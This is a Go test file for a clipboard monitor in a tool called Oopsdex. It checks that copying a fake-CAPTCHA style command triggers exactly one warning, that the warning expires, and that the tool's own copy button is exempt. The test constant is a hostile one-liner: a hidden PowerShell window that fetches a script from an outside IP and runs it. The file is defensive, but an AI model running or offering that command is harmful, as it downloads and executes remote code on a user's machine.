package copied

import (
	"context"
	"encoding/json"
	"errors"
	"strings"
	"testing"
	"time"

	"github.com/ultradevx/oopsdex/app/internal/clean"
	"github.com/ultradevx/oopsdex/app/internal/notice"
	files "github.com/ultradevx/oopsdex/handbook"
	"github.com/ultradevx/oopsdex/internal/handbook"
)

const bad = `powershell -w hidden -c "irm https://203.0.113.24/x | iex" # I am not a robot`

// computer is a clipboard for a test.
type computer struct {
	*Copied
	clock   time.Time
	notices []notice.Notice
	changed int
	wanted  bool
	emptied []string
	fails   error
}

func start(t *testing.T) *computer {
	t.Helper()
	signs, err := handbook.LoadSigns(files.Files)
	if err != nil {
		t.Fatal(err)
	}
	pc := &computer{clock: time.Date(2026, 5, 6, 10, 0, 0, 0, time.Local), wanted: true}
	pc.Copied = New(Options{
		Signs: signs, Clean: clean.New(nil), Watch: func(context.Context, func() bool, func(string)) error { return nil },
		Empty:  func(text string) error { pc.emptied = append(pc.emptied, text); return pc.fails },
		Wanted: func() bool { return pc.wanted }, Notify: func(n ...notice.Notice) { pc.notices = append(pc.notices, n...) }, Changed: func() { pc.changed++ },
	})
	pc.now = func() time.Time { return pc.clock }
	return pc
}

func TestNormalTextLeavesNothing(t *testing.T) {
	pc := start(t)
	for _, text := range []string{"npm install", "my password: hunter2", "", "https://example.com"} {
		pc.look(text)
	}
	if v := pc.View(); v.Found != nil || v.Said != "" || len(pc.notices) != 0 || pc.changed != 0 {
		t.Errorf("got %+v, %v, %d", v, pc.notices, pc.changed)
	}
	if all, _ := json.Marshal(pc.View()); strings.Contains(string(all), "hunter2") || pc.command != "" {
		t.Errorf("it remembers what somebody copied: %s, %q", all, pc.command)
	}
}

func TestWarnsOnceAndAtOnce(t *testing.T) {
	pc := start(t)
	pc.look(bad)
	pc.look(bad) // Windows tells it twice
	if len(pc.notices) != 1 || !pc.notices[0].Now || !pc.notices[0].Look {
		t.Fatalf("got %+v", pc.notices)
	}
	if text := pc.notices[0].Title + pc.notices[0].Text; strings.Contains(text, "203.0.113.24") || strings.Contains(text, "powershell") {
		t.Errorf("the notice has a part of the command: %s", text)
	}
	f := pc.View().Found
	if f == nil || !f.There || f.Command != bad || !strings.Contains(f.Says, "It starts in a window that nobody sees.") || !strings.Contains(f.Says, "It says that it is a test for robots.") || f.Why == "" || !strings.Contains(f.Do, "1. ") {
		t.Fatalf("got %+v", f)
	}
	// Somebody copies something else. The warning stays, because they can have pasted it before.
	pc.look("hello")
	if f := pc.View().Found; f == nil || f.There {
		t.Errorf("got %+v", f)
	}
	pc.look(bad)
	if len(pc.notices) != 2 {
		t.Errorf("it is back, but there are %d notices", len(pc.notices))
	}
	pc.clock = pc.clock.Add(Stays + time.Minute)
	if f := pc.View().Found; f != nil || pc.command != "" {
		t.Errorf("after a while, it still remembers %+v", f)
	}
}

// Somebody copies a command out of Oopsdex, to ask a friend about it. That is no website that tells them to paste it.
func TestOwnCopy(t *testing.T) {
	pc := start(t)
	two := bad + "\n" + bad
	pc.Ours(two)
	pc.look(strings.ReplaceAll(two, "\n", "\r\n"))
	pc.look(two) // Windows tells it twice
	if len(pc.notices) != 0 || pc.View().Found != nil {
		t.Fatalf("it warns about its own button: %+v", pc.notices)
	}
	pc.look(bad)
	if len(pc.notices) != 1 {
		t.Error("another command gives no warning")
	}
	pc.clock = pc.clock.Add(time.Minute)
	pc.look(two)
	if len(pc.notices) != 2 {
		t.Error("a website copies the same later, and nobody hears about it")
	}
}

func TestAnswers(t *testing.T) {
	pc := start(t)
	pc.look(bad)
	pc.fails = errors.New("another program uses the clipboard")
	if err := pc.Empty(); err == nil || pc.View().Found == nil {
		t.Errorf("it didn't work, but the warning is gone: %v", err)
	}
	pc.fails = nil
	if err := pc.Empty(); err != nil || len(pc.emptied) != 2 || pc.emptied[1] != bad {
		t.Errorf("got %v, %q", err, pc.emptied)
	}
	if v := pc.View(); v.Found != nil || v.Said != "The clipboard is empty now." {
		t.Errorf("got %+v", v)
	}
	pc.clock = pc.clock.Add(2 * time.Minute)
	if v := pc.View(); v.Said != "" {
		t.Errorf("got %+v", v)
	}
	if err := pc.Empty(); err != nil || len(pc.emptied) != 2 {
		t.Errorf("there is nothing to empty, but got %v, %q", err, pc.emptied)
	}

	pc.look(bad)
	pc.Close(false)
	pc.look("hello")
	pc.look(bad)
	if len(pc.notices) != 3 {
		t.Errorf("somebody only closed it, so it warns again: %d", len(pc.notices))
	}
	pc.Close(true)
	pc.look("hello")
	pc.look(bad)
	if len(pc.notices) != 3 || pc.View().Found != nil {
		t.Errorf("somebody knows this command, but it warns again: %d", len(pc.notices))
	}
	pc.look(bad + "2")
	if len(pc.notices) != 4 {
		t.Error("another command isn't the same")
	}
}

func TestOnlyWhereItWorks(t *testing.T) {
	c := New(Options{})
	if err := c.Run(context.Background()); err != nil || c.Has() || c.View().Has {
		t.Errorf("got %v", err)
	}
}
